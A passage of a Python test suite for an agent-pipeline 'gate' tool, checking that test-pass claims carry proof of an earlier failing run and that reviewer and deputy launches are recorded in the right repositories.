        return subprocess.run(["git", "-C", self.repo.dir, "rev-parse", "HEAD"], capture_output=True, text=True).stdout.strip()

    def tmpfile(self):
        path = os.path.join(self.repo.base, "red-result.txt")
        with open(path, "w") as fh:
            fh.write("3 failed\n")
        return path

    def file(self, evidence, verdict="pass", block="EXAMPLES TEST"):
        return self.af("check", "t", block, verdict, "--by", "t Deputy", "--evidence", evidence)

    def refuses(self, evidence):
        r = self.file(evidence)
        self.assertEqual(r.returncode, 1, evidence + "\n" + r.stdout + r.stderr)
        self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
        self.assertIn("EXAMPLES TEST", r.stderr)
        self.assertIn("red", r.stderr)
        self.assertNotIn("CHECK t EXAMPLES TEST", self.state())

    def accepts(self, evidence):
        self.ok("check", "t", "EXAMPLES TEST", "pass", "--by", "t Deputy", "--evidence", evidence)
        self.assertIn("| " + evidence + " |", self.state())

    def test_pass_without_red_proof_is_refused_and_says_what_is_missing(self):
        r = self.file("all green")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        for word in ("red <sha>", "red-run <path>", "no-red: <why>"):
            self.assertIn(word, r.stderr)
        self.assertNotIn("CHECK t EXAMPLES TEST", self.state())

    def test_words_that_only_look_like_proof_are_refused(self):
        for ev in ("red", "red at the start", "was red before", "tests were red: 3 failed", "red xyz",
                   "red: 3/3 failed", "tests red n/a", "red and/or green", "went red w/o reason", "red 1.0/2.0",
                   "red e.g./i.e.", "red 0000000", "red 20261222", "red defaced", "red-run /no/such/file",
                   "red abc/def", "red-run tests/no-such-file.log"):
            with self.subTest(ev=ev):
                self.refuses(ev)

    def test_a_sha_that_is_no_commit_of_this_repo_is_refused(self):
        self.refuses("red at 1a2b3c4: 3 failed")
        self.refuses("red 1a2b3c4d5e")

    def test_no_red_needs_five_non_space_characters_of_reason(self):
        for ev in ("no-red:", "no-red:  ", "no-red: x", "no-red:x    ", "no-red: a b c  "):
            with self.subTest(ev=ev):
                self.refuses(ev)

    def test_red_at_a_real_sha_is_filed_and_kept_in_the_line(self):
        sha = self.head()
        for ev in ("red at %s: 3 failed" % sha[:9], "red %s" % sha, "red-run %s: 2 failed" % sha[:7],
                   "RED AT %s: 1 failed" % sha[:8].upper()):
            with self.subTest(ev=ev):
                self.accepts(ev)

    def test_evidence_in_quotes_or_brackets_is_accepted(self):
        sha = self.head()
        for ev in ('"red %s"' % sha, "[red %s]" % sha, "(red at %s: 3 failed)" % sha[:9]):
            with self.subTest(ev=ev):
                self.accepts(ev)

    def test_red_run_existing_file_is_filed(self):
        path = self.tmpfile()
        for ev in ("red-run " + path, "red %s: 4 failed" % path, "red-run " + path + ", 3 failed"):
            with self.subTest(ev=ev):
                self.accepts(ev)

    def test_a_relative_path_is_taken_from_the_repo(self):
        with open(os.path.join(self.repo.dir, "red.log"), "w") as fh:
            fh.write("x\n")
        self.accepts("red-run red.log")
        self.accepts("red-run ./red.log")

    def test_a_home_path_is_accepted_when_the_file_exists(self):
        home = os.path.join(self.repo.base, "home")
        os.makedirs(home, exist_ok=True)
        with open(os.path.join(home, "a.txt"), "w") as fh:
            fh.write("x\n")
        r = self.af("check", "t", "EXAMPLES TEST", "pass", "--by", "t Deputy", "--evidence", "red ~/a.txt",
                    env={"HOME": home})
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_no_red_with_a_reason_is_filed_and_stays_visible(self):
        self.accepts("no-red: guard was green already")
        self.accepts("no-red: regression guard, already green before the change")

    def test_a_fail_line_and_other_blocks_need_no_red_proof(self):
        self.ok("check", "t", "EXAMPLES TEST", "fail", "--by", "t Deputy", "--evidence", "3 tests still fail")
        self.ok("check", "t", "BUILD", "pass", "--by", "t Deputy", "--evidence", "ok")
        self.ok("check", "t", "RELATED TESTS", "pass", "--by", "t Deputy", "--evidence", "all green " + TESTF)


if __name__ == "__main__":
    unittest.main()


@only_own
class TestChildRepoGateLaunches(GateBase):
    """child-gate-launches: the parent's main manager launched the deputy and the reviewer (records in the parent's git
    dir); the branch lives in a child repo worktree. The gate run from the parent with --dir in the child reads the
    launch records of the --dir repo AND of the root, never of a third repo."""

    def setUp(self):
        super().setUp()
        os.remove(os.path.join(self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip(),
                               "agent_launches.jsonl"))
        self.child = os.path.join(self.repo.base, "kid")
        subprocess.run(["git", "clone", "-q", self.origin, self.child], check=True, capture_output=True)
        subprocess.run(["git", "-C", self.child, "checkout", "-q", "feat"], check=True, capture_output=True)
        subprocess.run(["git", "-C", self.child, "fetch", "-q", self.repo.dir, "tag", "base"], check=True,
                       capture_output=True)
        with open(os.path.join(self.repo.dir, "agent_repo.conf"), "a") as fh:
            fh.write("child_repos=kid:%s\n" % self.child)
        with open(os.path.join(self.child, "agent_repo.conf"), "w") as fh:
            fh.write("parent_repo=%s\n" % self.repo.dir)
        with open(os.path.join(self.child, ".git", "info", "exclude"), "a") as fh:
            fh.write("agent_repo.conf\n")
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")

    def child_gate(self):
        return self.gate("--branch", "feat", dirpath=self.child)

    def test_launches_recorded_in_the_parent_only_keep_the_fast_lane(self):
        deputy_launched(self.repo.dir, "t")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "auto-pipeline Manager", "--evidence", "read it")
        r = self.child_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE PASS t")

    def test_a_reviewer_launched_in_the_parent_only_is_accepted(self):
        main_launched(self.repo.dir, "t")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        r = self.child_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_launches_only_in_an_unrelated_third_repo_still_refuse(self):
        third = os.path.join(self.repo.base, "third")
        os.mkdir(third)
        subprocess.run(["git", "init", "-q", third], check=True, capture_output=True)
        main_launched(third, "t")
        self.ok("check", "t", "PR REVIEW", "pass", "--by", "t Reviewer", "--evidence", "read it")
        r = self.child_gate()
        self.assertEqual(r.returncode, 1, r.stdout)
        self.assertIn("PR REVIEW: no reviewer launched by the main manager for t, not accepted", r.stdout.splitlines())
